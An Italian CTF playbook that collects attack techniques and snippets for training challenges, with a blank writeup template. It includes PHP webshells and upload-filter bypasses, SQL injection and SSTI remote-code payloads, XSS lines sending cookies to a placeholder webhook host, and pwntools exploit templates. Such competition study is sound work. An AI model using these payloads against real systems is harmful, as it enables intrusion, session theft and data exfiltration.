---
tags:
  - cyberchallenge
  - ctf
  - writeup
  - security
---

# 🚩 CyberChallenge – Playbook & Writeups

Raccolta operativa di tecniche, snippet pronti all'uso per le challenge CTF/CyberChallenge e writeup delle sfide risolte.

## 📌 Indice
- [[#🌐 Web Security]]
- [[#🔐 Cryptography]]
- [[#💣 Binary Exploitation (Pwn)]]
- [[#⚙️ Reverse Engineering]]
- [[#🔍 Forensics, Network & Misc]]
- [[#📝 Writeups Challenge Risolte]]

---

## 🌐 Web Security

### 🍪 Cookies & Sessioni
- **Ispezione e modifica:** in browser apri DevTools (`F12`) → **Application / Storage → Cookies** per leggere e modificare i valori (oppure usa **Burp Suite** / `curl -b "cookie=valore"`).
- **Decodifica rapida:** passa il valore del cookie su **CyberChef** (_Magic_, _From Base64_, _URL Decode_, _From Hex_, _JWT Decode_) per capire se contiene dati serializzati, JSON, flag o parametri manipolabili (`role=user` → `role=admin`).
- **Flask Session Cookie:** riconoscibile dal formato `eyJ... . timestamp . signature` (simile a un JWT ma solo firmato, non cifrato).
  - La prima parte è leggibile in Base64url anche senza chiave (`flask-unsign --decode --cookie "..."`).
  - Se la `SECRET_KEY` è debole si può crackare e forgiare un nuovo cookie admin:
    ```bash
    flask-unsign --wordlist /usr/share/wordlists/rockyou.txt --unsign --cookie "<COOKIE>"
    flask-unsign --sign --cookie "{'user': 'admin'}" --secret "<SECRET_KEY>"
    ```
- **JSON Web Token (JWT):** formato `header.payload.signature`.
  - **`alg: none`:** prova a cambiare `alg` in `"none"` nell'header e rimuovere la firma (lasciando il punto finale `header.payload.`).
  - **Bruteforce secret (HS256):** `hashcat -m 16500 jwt.txt rockyou.txt` oppure `john jwt.txt --wordlist=rockyou.txt`.
  - **Key Confusion (RS256 → HS256):** se il server espone la chiave pubblica RSA (es. `/jwks.json` o `/public.pem`), a volte accetta un token firmato con `HS256` usando la chiave pubblica come segreto HMAC.
  - **`kid` Injection:** se l'header usa `"kid"`, testa Path Traversal (`"kid": "../../dev/null"` firmando con stringa vuota) o SQL Injection.

---

### 🐘 PHP Type Juggling
- **Confronto debole (`==`):** a differenza di `===` (che verifica tipo e valore), l'operatore `==` esegue una conversione implicita (_type juggling_) prima di confrontare due operandi.
- **Notazione scientifica su stringhe (`0e...`):** quando due stringhe iniziano con `0e` seguito esclusivamente da cifre decimali (`0-9`), PHP le interpreta entrambe come numeri in notazione scientifica ($0 \times 10^n = 0$), valutando `0 == 0` come `true` anche se le stringhe sono diverse.

```python
import hashlib

i = 0
while True:
    cand = f"0e{i}".encode()
    h = hashlib.md5(cand).hexdigest()[:24]  # adatta lo slice alla lunghezza richiesta
    if h.startswith("0e") and h[2:].isdigit():
        print(f"Payload: {cand.decode()} -> Hash: {h}")
        break
    i += 1
```

**Varianti frequenti:**
- **Due parametri diversi (`md5($a) == md5($b)`):** non serve bruteforce; bastano due input noti con hash `0e<30_cifre>`:
  - **MD5:** `QNKCDZO` e `240610708` (anche `s878926199a`, `s155964671a`)
  - **SHA1:** `aaroZmOk` e `aaK1STfY`
  - **Input uguale all'hash (`$x == md5($x)`):** `0e215962017` (MD5 inizia per `0e2912...` ed è solo cifre!)
- **Array injection su `strcmp()` / `md5()`:** passando `?param[]=1` via query string o JSON, `md5($_GET['param'])` restituisce `NULL` (con warning), e in PHP `NULL == false` o `strcmp(array(), "secret") == 0` risulta vero su versioni PHP precedenti alla 8.0.
- **Confronti stringa ↔ intero (PHP < 8.0):** `"0e123abc" == 0` o `"admin" == 0` (stringa non numerica convertita a `0` in PHP < 8.0; in PHP 8.0 `"admin" == 0` è `false`, ma `"0" == 0` resta `true`).
- **JSON Type Juggling:** se un endpoint fa `json_decode()` e poi `if ($input['password'] == $secret)`, inviare `{"password": true}` (in PHP `true == "qualsiasi_stringa_non_vuota"` è sempre `true`!) oppure `{"password": 0}`.
- **`in_array($x, $list)` senza 3° parametro `true`:** usa confronto debole (`==`); se `$list` contiene un `0`, `"qualsiasi_stringa"` può matchare su PHP < 8.

---

### 📤 PHP File Uploading Injection
- **Testa l'upload base:** carica un'immagine legittima (`.jpg` o `.png`) e guarda nella risposta HTTP (o ispezionando la pagina) **il percorso esatto** in cui viene salvata (es. `/uploads/nomefile.jpg`).
- **Sonda i controlli lato client vs lato server:** prova a caricare un semplice file `test.php` con dentro `<?php phpinfo(); ?>` intercettando la richiesta con **Burp Suite** (così aggiri eventuali controlli JavaScript nel browser).

Poi è possibile leggere file o eseguire comandi così:

```php
<?php
var_dump(scandir('/'));
echo file_get_contents('/flag.txt');
?>
```

Webshell parametrica minimale (comoda per esplorare rapidamente):
```php
<?php system($_GET['cmd']); ?>
```

**Tecniche di bypass dei filtri sull'upload:**
- **Estensioni alternative PHP:** `.php5`, `.php7`, `.phtml`, `.phar`, `.pht`, `.inc`, oppure case-sensitivity `.pHp` / `.PHP`.
- **Bypass blacklist / regex deboli:**
  - Doppia estensione: `shell.php.jpg` (se Apache è mal configurato) o `shell.jpg.php`.
  - Caratteri extra (su server datati/Windows): `shell.php%00.jpg`, `shell.php `, `shell.php.`
- **Spoofing `Content-Type` (MIME type):** in Burp cambia l'header della parte multipart da `application/x-php` a `image/jpeg` o `image/png`.
- **Magic Bytes / Polyglot (`getimagesize()` / `exif_imagetype()`):** aggiungi l'header di un'immagine valida all'inizio del file PHP:
  ```php
  GIF89a;
  <?php system($_GET['cmd']); ?>
  ```
  *(Oppure per JPEG `FF D8 FF E0` / PNG `89 50 4E 47 0D 0A 1A 0A` seguiti dal tag `<?php ... ?>` in un chunk/commento EXIF con `exiftool -Comment='<?php system($_GET["cmd"]); ?>' img.jpg -o shell.php`).*
- **Upload `.htaccess` (Apache):** se puoi caricare `.htaccess` nella stessa cartella degli upload, abilita l'esecuzione PHP anche sui `.jpg`:
  ```apache
  AddType application/x-httpd-php .jpg
  ```
- **Path Traversal sul `filename`:** in Burp prova `filename="../shell.php"` se la cartella `/uploads/` ha l'esecuzione PHP disabilitata.

---

### 💉 SQL Injection (SQLi)
- **Test rapidi:** `'`, `"`, `' OR 1=1-- -`, `admin'-- -`, `1' ORDER BY 1-- -`.
- **Auth Bypass classico:** `' OR '1'='1'-- -` oppure `' UNION SELECT 1, 'admin', '<hash_noto>'-- -` (utile quando il login confronta l'hash della password restituita dalla query).
- **UNION-based:**
  1. Trova il numero di colonne con `ORDER BY 1-- -`, `ORDER BY 2-- -`, ... (oppure `UNION SELECT NULL,NULL,...-- -`).
  2. Trova le colonne stampate a schermo: `UNION SELECT 1,2,3-- -`.
  3. Estrai tabelle e colonne:
     - **MySQL / MariaDB:** `SELECT table_name, column_name FROM information_schema.columns WHERE table_schema=database()`
     - **SQLite:** `SELECT name, sql FROM sqlite_master WHERE type='table'`
     - **PostgreSQL:** `SELECT table_name FROM information_schema.tables WHERE table_schema='public'`
- **Blind SQLi (Boolean / Time-based) – Template Python:**

```python
import requests, string

URL = "http://target/check"
CHARSET = string.ascii_lowercase + string.digits + "{}_-"
flag = ""

while not flag.endswith("}"):
    for c in CHARSET:
        payload = f"' OR SUBSTR((SELECT flag FROM flags LIMIT 1), {len(flag)+1}, 1)='{c}'-- -"
        r = requests.get(URL, params={"q": payload})
        if "OK" in r.text:  # oppure r.elapsed.total_seconds() > 2 per time-based
            flag += c
            print(flag)
            break
```

> [!tip] Bypass filtri SQLi comuni
> - Spazi filtrati → usa `/**/`, `%09`, `%0a`, parentesi `UNION(SELECT(1),2)`.
> - `UNION` / `SELECT` filtrati (non ricorsivi) → `UNunionION` / `SEselectLECT` o case misto `UnIoN`.
> - Apici filtrati → usa rappresentazione hex `0x61646d696e` (MySQL) o `CHAR(97,100,...)`.

---

### 📂 LFI / Path Traversal & PHP Wrappers
- **Test base:** `?file=../../../../etc/passwd` (o `....//....//etc/passwd` se `../` viene rimosso in modo non ricorsivo).
- **PHP Wrappers (leggere codice sorgente PHP senza eseguirlo):**
  - `php://filter/convert.base64-encode/resource=index.php` → decodifica il Base64 risultante per leggere credenziali/logica in `config.php`, `index.php`, ecc.
  - `php://input` (con payload PHP nel body POST, se `allow_url_include=On`).
  - `data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+`
- **LFI → RCE:**
  - **Log Poisoning:** inserisci `<?php system($_GET['cmd']); ?>` nello `User-Agent` (Apache/Nginx access log: `/var/log/apache2/access.log` o `/var/log/nginx/access.log`) o nel username SSH (`/var/log/auth.log`), poi includi il file di log via LFI.
  - **Session / `/proc/self/environ` / `/proc/self/fd/...`:** includi `/var/lib/php/sessions/sess_<PHPSESSID>` se controlli un campo salvato in sessione.

---

### 🧩 SSTI (Server-Side Template Injection)
- **Identificazione (Polyglot):** `{{7*7}}`, `${7*7}`, `<%= 7*7 %>`, `#{7*7}`.
  - Se `{{7*'7'}}` stampa `7777777` → **Jinja2** (Python/Flask).
  - Se `{{7*'7'}}` stampa `49` → **Twig** (PHP).
- **Jinja2 (Flask) RCE rapida:**
  ```python
  {{ cycler.__init__.__globals__.os.popen('cat /flag*').read() }}
  # Alternative se cycler è filtrato:
  {{ lipsum.__globals__['os'].popen('id').read() }}
  {{ namespace.__init__.__globals__.os.popen('id').read() }}
  ```
- **Bypass filtri comuni in Jinja2:**
  - `.` filtrato → usa `['__globals__']` o `|attr('__globals__')`.
  - `_` filtrato → passa le stringhe via query/header HTTP: `request.args.a` (es. `?a=__globals__`).
  - `{{ }}` filtrati → usa `{% print(...) %}` o `{% if ... %}`.

---

### ⚡ XSS, CSRF, SSRF & Command Injection
- **XSS (Cross-Site Scripting):** spesso nelle CTF c'è un bot admin che visita un link.
  - Payload base: `<script>fetch('https://WEBHOOK/?c='+encodeURIComponent(document.cookie))</script>`
  - Alternative senza `<script>`: `<img src=x onerror="fetch('...')">`, `<svg onload="...">`.
  - Se `HttpOnly` blocca `document.cookie`, leggi invece una pagina autenticata con `fetch('/admin').then(r=>r.text()).then(t=>fetch('https://WEBHOOK', {method:'POST', body:t}))`.
- **SSRF (Server-Side Request Forgery):**
  - Target classici: `http://127.0.0.1:PORT/`, `http://localhost/`, `http://[::1]/`, `http://0.0.0.0/`, `http://169.254.169.254/latest/meta-data/`, `file:///etc/passwd`, `gopher://`.
  - Bypass blacklist IP: `127.1`, `2130706433` (decimale), `0x7f000001`, DNS rebinding / dominio che risolve a `127.0.0.1` (es. `localtest.me`), oppure redirect HTTP `302` da un tuo server verso `http://127.0.0.1/`.
- **OS Command Injection:**
  - Separatori: `; id`, `| id`, `|| id`, `&& id`, `` `id` ``, `$(id)`, newline `%0a`.
  - Bypass spazi: `${IFS}` (`cat${IFS}/flag.txt`), `<` (`cat</flag.txt`).
  - Bypass blacklist parole (`flag`, `cat`): `c'a't /fl''ag*`, `tac`, `head`, `tail`, `base64 /fl?g.txt`.

---

## 🔐 Cryptography

### 🔍 Ricognizione & Encoding
- **CyberChef:** primo strumento da provare (*Magic*, *From Base64*, *From Hex*, *From Binary*, *XOR Brute Force*).
- **XOR:**
  - `A ⊕ B = C` ⇒ `A ⊕ C = B` (se conosci i primi byte del plaintext, es. `CCIT{` o `flag{`, fai XOR con i primi byte del ciphertext per recuperare la chiave!).
  - Single-byte XOR: testa tutte le 256 chiavi cercando solo caratteri ASCII stampabili o il prefisso della flag.
  - Repeating-key XOR: trova la lunghezza della chiave con distanza di Hamming / indice di coincidenza, poi risolvi colonna per colonna come single-byte XOR.

---

### 🔑 RSA – Attacchi Classici
Formula base: $c \equiv m^e \pmod n$, $d \equiv e^{-1} \pmod{\varphi(n)}$, $\varphi(n) = (p-1)(q-1)$.

| Condizione sospetta | Attacco | Come risolverlo |
| :--- | :--- | :--- |
| `e` piccolo (es. `e = 3`) e $m^e < n$ | **Low Public Exponent** | Radice `e`-esima intera: `gmpy2.iroot(c, e)` |
| `e` piccolo con stesso `m` inviato a `e` moduli diversi | **Håstad's Broadcast** | Chinese Remainder Theorem (`CRT`) sui vari `(c_i, n_i)` + `iroot(..., e)` |
| `n` piccolo (< 512 bit) o già noto | **Fattorizzazione diretta** | FactorDB (`factordb.com`), `yafu`, `msieve`, `cado-nfs` |
| `p` e `q` molto vicini | **Fermat Factorization** | Loop a partire da `isqrt(n)` finché `a^2 - n` è quadrato perfetto |
| `d` molto piccolo ($d < \frac{1}{3} n^{1/4}$) | **Wiener's Attack** | Frazioni continue su $e/n$ (libreria `owiener`) |
| Stesso `n` e `m`, esponenti coprimi `e1`, `e2` | **Common Modulus** | Identità di Bézout: $a e_1 + b e_2 = 1 \implies m \equiv c_1^a c_2^b \pmod n$ |
| Più chiavi condividono un fattore (`gcd(n1, n2) > 1`) | **Shared Prime** | `p = math.gcd(n1, n2)` |

**Template Python RSA (`pycryptodome` + `gmpy2`):**
```python
from Crypto.Util.number import long_to_bytes, inverse
import gmpy2

# Esempio decifratura standard noti p, q, e, c:
phi = (p - 1) * (q - 1)
d = inverse(e, phi)
m = pow(c, d, n)
print(long_to_bytes(m))

# Esempio Fermat factorization:
a = gmpy2.isqrt(n) + 1
while not gmpy2.is_square(a * a - n):
    a += 1
b = gmpy2.isqrt(a * a - n)
p, q = int(a - b), int(a + b)
```

---

### 🧱 AES & Block Ciphers
- **AES-ECB:** blocchi uguali di plaintext producono blocchi uguali di ciphertext.
  - **ECB Byte-at-a-Time Oracle:** se l'oracle cifra `tuo_input || segreto`, invia un prefisso lungo `block_size - 1 - len(known)` per far finire 1 byte sconosciuto alla fine di un blocco, poi bruteforca tutti i 256 byte confrontando il blocco risultante.
- **AES-CBC:**
  - **Bit-Flipping Attack:** modificando il byte `i` del blocco ciphertext $C_{k-1}$ (o dell'IV per il primo blocco), nel blocco decifrato $P_k$ lo stesso byte `i` cambia di esattamente $C'_{k-1}[i] \oplus C_{k-1}[i]$ (il blocco $P_{k-1}$ risulterà corrotto, ma $P_k$ sarà controllato).
    $$\Delta = \text{char\_attuale} \oplus \text{char\_desiderato} \implies C'_{k-1}[i] = C_{k-1}[i] \oplus \Delta$$
  - **Padding Oracle:** se il server distingue tra *padding PKCS#7 invalido* e *padding valido ma errore applicativo*, è possibile decifrare l'intero ciphertext blocco per blocco.
- **Stream Ciphers / CTR / ChaCha20 (Nonce Reuse):** se due messaggi usano stesso `(key, nonce)`, $C_1 \oplus C_2 = P_1 \oplus P_2$ (crib-dragging).

---

### 🎲 PRNG, Hash & Elliptic Curves
- **LCG (Linear Congruential Generator):** $s_{n+1} = (a \cdot s_n + c) \pmod m$. Con poche uscite consecutive si recuperano `m` (via `gcd` delle differenze), `a` e `c`.
- **Mersenne Twister (`random` di Python):** osservando 624 output interi a 32 bit di `random.getrandbits(32)`, si ricostruisce lo stato interno completo (libreria `randcrack`).
- **Hash Length Extension (`MD5`/`SHA1`/`SHA256`):** su costruzioni vulnerabili `H(secret || message)`, se conosci `len(secret)` e `H`, puoi appendere dati controllati senza conoscere `secret` (tool: `hashpump` / `hashpumpy`).
- **Diffie-Hellman / ECC:** controlla sempre ordini di sottogruppi piccoli (`Pohlig-Hellman` con SageMath `discrete_log`), curve singolari o parametri deboli.

---

## 💣 Binary Exploitation (Pwn)

### 🔎 Ricognizione Iniziale
```bash
file ./chall
checksec --file=./chall      # NX, Canary, PIE, RELRO
strings ./chall | grep -iE "flag|win|sh"
ltrace ./chall               # chiamate a libreria (strcmp, malloc, puts...)
strace ./chall               # syscall (open, read, write...)
```

---

### 💥 Stack Buffer Overflow & Ret2Win
1. **Trova l'offset fino a RIP/EIP** con `pwntools` / `pwndbg`:
   ```bash
   python3 -c "from pwn import *; print(cyclic(200).decode())" | ./chall
   # In gdb/pwndbg dopo il crash, leggi il valore in RSP/RIP o EIP:
   # cyclic -l <valore_letto>
   ```
2. **Allineamento dello stack (x86_64):** se su Ubuntu/glibc moderno il salto a `win()` crasha su un'istruzione `movaps` dentro `system()` / `printf()`, inserisci un gadget `ret;` prima dell'indirizzo di `win()` per riallineare RSP a 16 byte.

**Template `pwntools` completo (locale + remoto):**
```python
from pwn import *

context.binary = elf = ELF('./chall')
context.log_level = 'info'

if args.REMOTE:
    io = remote('chall.cyberchallenge.it', 12345)
else:
    io = process(elf.path)
    # gdb.attach(io, 'b *main')

offset = 72
ret = ROP(elf).find_gadget(['ret'])[0]
payload = flat(
    b'A' * offset,
    ret,              # allineamento 16-byte x86_64
    elf.sym['win']
)

io.sendlineafter(b'> ', payload)
io.interactive()
```

---

### 🖨️ Format String Vulnerability (`printf(user_input)`)
- **Leak stack / Canary / PIE:** invia `%p.%p.%p.%p.%p.%p...` o `%10$p` per leggere puntatori sullo stack (il canary su x86_64 finisce sempre con `00` ed è lungo 8 byte, es. `0x...00`).
- **Trova l'offset del tuo input sullo stack:** invia `AAAAAAAA.%6$p.%7$p.%8$p...` finché non vedi `0x4141414141414141`.
- **Arbitrary Write (`%n`):** con `pwntools`:
  ```python
  payload = fmtstr_payload(offset, {elf.got['exit']: elf.sym['win']})
  ```

---

### 🔗 ROP, Ret2Libc & Protezioni
| Protezione | Significato | Strategia tipica di bypass |
| :--- | :--- | :--- |
| **No NX** | Stack eseguibile | Inserisci shellcode nello stack e salta lì (`jmp rsp` o indirizzo buffer) |
| **NX abilitato** | Stack non eseguibile | **ROP** (`ROPgadget --binary ./chall`) o **Ret2Libc** (`system("/bin/sh")`) |
| **Stack Canary** | Valore random prima di saved RBP/RIP | Leak via Format String / off-by-one / bruteforce byte-per-byte su fork server |
| **PIE abilitato** | Indirizzi del binario randomizzati | Leak di un indirizzo di ritorno/funzione sullo stack → sottrai offset per ottenere `elf.address` |
| **ASLR (remoto)** | Indirizzi di `libc` randomizzati | Leak di un puntatore GOT (es. `puts(elf.got['puts'])`), identifica versione libc (`libc.blukat.me`), calcola `libc.address` e richiama `main` |

> [!note] Tip pratico su Ret2Libc
> Nel primo stage: `pop rdi; ret` → `elf.got['puts']` → `elf.plt['puts']` → `elf.sym['main']`.
> Ricevi i 6 byte di leak (`u64(leak.ljust(8, b'\x00'))`), calcola `libc.address = leaked - libc.sym['puts']`, poi al secondo giro invia `ret` → `pop rdi; ret` → `next(libc.search(b'/bin/sh'))` → `libc.sym['system']`.

---

## ⚙️ Reverse Engineering

### 🛠️ Analisi Statica (Ghidra / IDA / objdump)
1. **Triage iniziale:** `file`, `strings`, `nm` / `readelf -s` (se non è stripped!).
2. **In Ghidra:**
   - Apri **Defined Strings** e cerca messaggi chiave (`"Correct"`, `"Flag"`, `"Access denied"`, `"Try again"`), poi segui i **XREF** per arrivare direttamente alla funzione di controllo senza perdere tempo sul boilerplate.
   - Rinomina variabili (`L`) e parametri appena capisci cosa fanno (`input`, `key`, `len`).
   - Guarda costanti sospette (`0x5a`, tabelle S-box, array di byte confrontati uno a uno).

### 🐛 Analisi Dinamica (`gdb` / `pwndbg` / `ltrace`)
- Spesso `ltrace ./chall` rivela subito chiamate a `strcmp(user_input, "segreto")` o `strncmp`.
- **In `gdb`:**
  - `info functions` → lista funzioni (se non stripped).
  - `b *0x401234` → breakpoint prima del confronto o del salto `jne`/`je`.
  - `x/s $rdi` / `x/s $rsi` → ispeziona gli argomenti passati a `strcmp` su x86_64!
  - `set $eflags ^= (1 << 6)` (toggle Zero Flag) o `jump *<addr>` per bypassare un controllo al volo.

### 📦 Formati Speciali & Automazione con Z3
- **Python (`.pyc` / PyInstaller):**
  - Estrai eseguibile PyInstaller: `python3 pyinstxtractor.py chall.exe`
  - Decompila `.pyc`: `pycdc` / `uncompyle6` / `decompyle3` (o `dis.dis()`).
- **Java / Android:** `jadx-gui chall.jar` o `apktool`.
- **.NET / C#:** `dnSpy` / `AvaloniaILSpy`.
- **Crackme con equazioni / vincoli complessi → `z3-solver`:**

```python
from z3 import *

s = Solver()
flag = [BitVec(f'f_{i}', 8) for i in range(20)]

for c in flag:
    s.add(c >= 0x20, c <= 0x7e)  # ASCII stampabile

# Esempio vincoli estratti da Ghidra:
# s.add(flag[0] ^ flag[1] == 0x20)
# s.add(flag[2] + flag[3] == 150)

if s.check() == sat:
    m = s.model()
    print(bytes([m[c].as_long() for c in flag]))
```

---

## 🔍 Forensics, Network & Misc

### 🌐 Network & PCAP (`Wireshark` / `tshark`)
- **In Wireshark:**
  - `Ctrl+F` → cerca stringhe (`CCIT`, `flag`, `password`) impostando *Packet bytes* / *Packet details*.
  - Tasto destro su un pacchetto → **Follow → TCP Stream** / **HTTP Stream**.
  - **File → Export Objects → HTTP / SMB / TFTP** per estrarre file trasferiti al volo.
  - Filtri rapidi: `http.request.method == "POST"`, `dns`, `icmp`, `tcp.stream eq 0`, `frame contains "flag"`.
- **Da terminale con `tshark`:**
  ```bash
  tshark -r capture.pcap -Y "http" -T fields -e http.request.uri
  tshark -r capture.pcap -Y "dns.qry.name" -T fields -e dns.qry.name
  ```
- **Traffico TLS cifrato:** se trovi un file `sslkeylog.txt` / `keylog.log`, caricalo in Wireshark da *Edit → Preferences → Protocols → TLS → (Pre)-Master-Secret log filename*.

---

### 🖼️ Steganografia & File Carving
```bash
file mystery.bin
exiftool mystery.png              # metadati, commenti, autore
strings -n 6 mystery.png | tail   # dati accodati a fine file
binwalk -e mystery.png            # estrae file zip/immagini nascoste dentro altri file
foremost -i disk.img -o out/      # file carving
xxd mystery.png | head            # controlla magic bytes (es. PNG corrotta: 89 50 4E 47 0D 0A 1A 0A)
```
- **Immagini PNG/BMP:** `zsteg -a image.png` (controlla automaticamente tutti i bit plane LSB RGB/Alpha!).
- **Immagini JPEG:** `steghide info image.jpg` / `steghide extract -sf image.jpg` (con password vuota o wordlist via `stegseek`).
- **Audio WAV/MP3:** controlla lo spettrogramma su **Audacity** o **Sonic Visualiser** (spesso ci sono testi disegnati nelle alte frequenze!).
- **Archivi protetti / Git:**
  - `zip2john secret.zip > hash.txt && john hash.txt --wordlist=rockyou.txt` (o `fcrackzip -u -D -p rockyou.txt secret.zip`).
  - Se trovi una cartella `.git` esposta (web o zip): `git log --all --stat` e `git show <commit>` per recuperare file/flag eliminati dai commit precedenti.

---

### 🐍 PyJail & Misc
- **Python Jail Escape:**
  - Se `eval()`/`exec()` blocca parole chiave o builtins:
    ```python
    ().__class__.__bases__[0].__subclasses__()  # cerca os._wrap_close o Popen
    ```
  - Accesso rapido a shell se disponibile: `breakpoint()` (apre `pdb`), `help()` (in pager `less`, poi `!sh`).
  - Bypass filtri stringhe: concatenazione `'o'+'s'`, `chr(111)+chr(115)`, Unicode normalization (`ｅｖａｌ` / `ｏｓ` con caratteri fullwidth spesso normalizzati da Python!).

---

## 📝 Writeups Challenge Risolte

> [!tip] Template per aggiungere una nuova challenge
> Copia questo blocco qui sotto per ogni sfida che risolviamo insieme.

### [Titolo Challenge] – *(Categoria · Punteggio/Evento)*
- **Obiettivo / Traccia:** breve descrizione della challenge.
- **Analisi:** cosa abbiamo trovato ispezionando sorgente / traffico / binario.
- **Vulnerabilità & Soluzione:** spiegazione del bug e del perché funziona il payload.
- **Exploit / Payload:**
  ```python
  # script o payload finale
  ```
- **Flag & Takeaway:** `flag{...}` — cosa ricordarsi per la prossima volta.
